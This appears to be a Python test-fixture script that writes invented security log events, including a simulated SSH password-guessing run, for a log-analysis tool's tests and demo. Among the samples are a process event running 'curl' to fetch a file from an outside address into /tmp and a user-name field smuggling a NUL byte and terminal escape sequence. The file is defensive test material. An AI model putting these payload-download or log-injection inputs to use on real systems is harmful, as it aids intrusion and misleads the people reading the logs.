"""Events for the tests and for the demo. All of them are invented.

python tests/samples.py events.jsonl           a small demo
python tests/samples.py attack.jsonl attack    somebody guesses passwords
"""

from __future__ import annotations

import json
import sys
from datetime import UTC, datetime, timedelta
from pathlib import Path

NOON = datetime(2026, 12, 30, 12, tzinfo=UTC)
NOON_TEXT = "2026-12-30T12:00:00.000000Z"


def raw(minute: float = 0, **fields: object) -> dict[str, object]:
    """An event as a program sends it. The first "_" of a name stands for a dot."""
    names = {name.replace("_", ".", 1): value for name, value in fields.items()}
    return {"@timestamp": (NOON + timedelta(minutes=minute)).isoformat(), **names}


def ssh_login(second: int, user: str, outcome: str, source: str = "198.51.100.7") -> str:
    word = "Failed" if outcome == "failure" else "Accepted"
    moment = datetime(2026, 12, 30, 8, 14, tzinfo=UTC) + timedelta(seconds=second)
    return json.dumps(
        {
            "@timestamp": moment.isoformat(),
            "event": {"module": "sshd", "category": ["authentication"], "outcome": outcome},
            "host": {"name": "web01.example.com"},
            "source": {"ip": source, "port": 40100 + second},
            "user": {"name": user},
            "message": f"{word} password for {user} from {source} port {40100 + second} ssh2",
        }
    )


def demo() -> list[str]:
    return [
        ssh_login(1, "admin", "failure"),
        ssh_login(3, "root", "failure"),
        ssh_login(5, "deploy", "failure"),
        # The same computer, but this server also has IPv6.
        ssh_login(7, "deploy", "failure", source="::ffff:198.51.100.7"),
        ssh_login(9, "deploy", "success"),
        # The same names, but written with dots. And the time zone is another one.
        json.dumps(
            {
                "@timestamp": "2026-12-30T13:15:02.5+05:00",
                "event.module": "auditd",
                "event.category": "process",
                "event.type": "start",
                "host.name": "WEB01.example.com",
                "user.name": "deploy",
                "process.command_line": "curl -o /tmp/x http://203.0.113.9/x",
                "process.pid": 5120,
            }
        ),
        json.dumps(
            {
                "@timestamp": "2026-12-30T08:15:04Z",
                "event.module": "dns",
                "event.category": "network",
                "source.ip": "192.0.2.20",
                "dns.question.name": "Updates.Example.NET.",
            }
        ),
        # The attacker wants to be on top of every list, and to clear the screen.
        json.dumps(
            {
                "@timestamp": "2099-01-01T00:00:00Z",
                "event.module": "web",
                "source.ip": "203.0.113.9",
                "user.name": "root\u0000\u001b[2J",
                "message": "nothing to see here",
            }
        ),
        # A spelling mistake. No rule would ever find this event.
        json.dumps({"@timestamp": "2026-12-30T08:16:00Z", "source.adress": "203.0.113.9"}),
    ]


def attack() -> list[str]:
    """200 passwords for six users, and one of them is right. Two other people work normally."""
    users = ("root", "admin", "backup", "deploy", "test", "oracle")
    attacker = "203.0.113.50"
    return [
        ssh_login(60, "ijlal", "failure", source="192.0.2.20"),
        ssh_login(65, "ijlal", "success", source="192.0.2.20"),
        *(ssh_login(100 + i, users[i % 6], "failure", source=attacker) for i in range(200)),
        ssh_login(301, "backup", "success", source=attacker),
        ssh_login(400, "deploy", "success", source="192.0.2.21"),
    ]


if __name__ == "__main__":
    lines = attack() if sys.argv[2:] == ["attack"] else demo()
    Path(sys.argv[1]).write_text("".join(line + "\n" for line in lines))
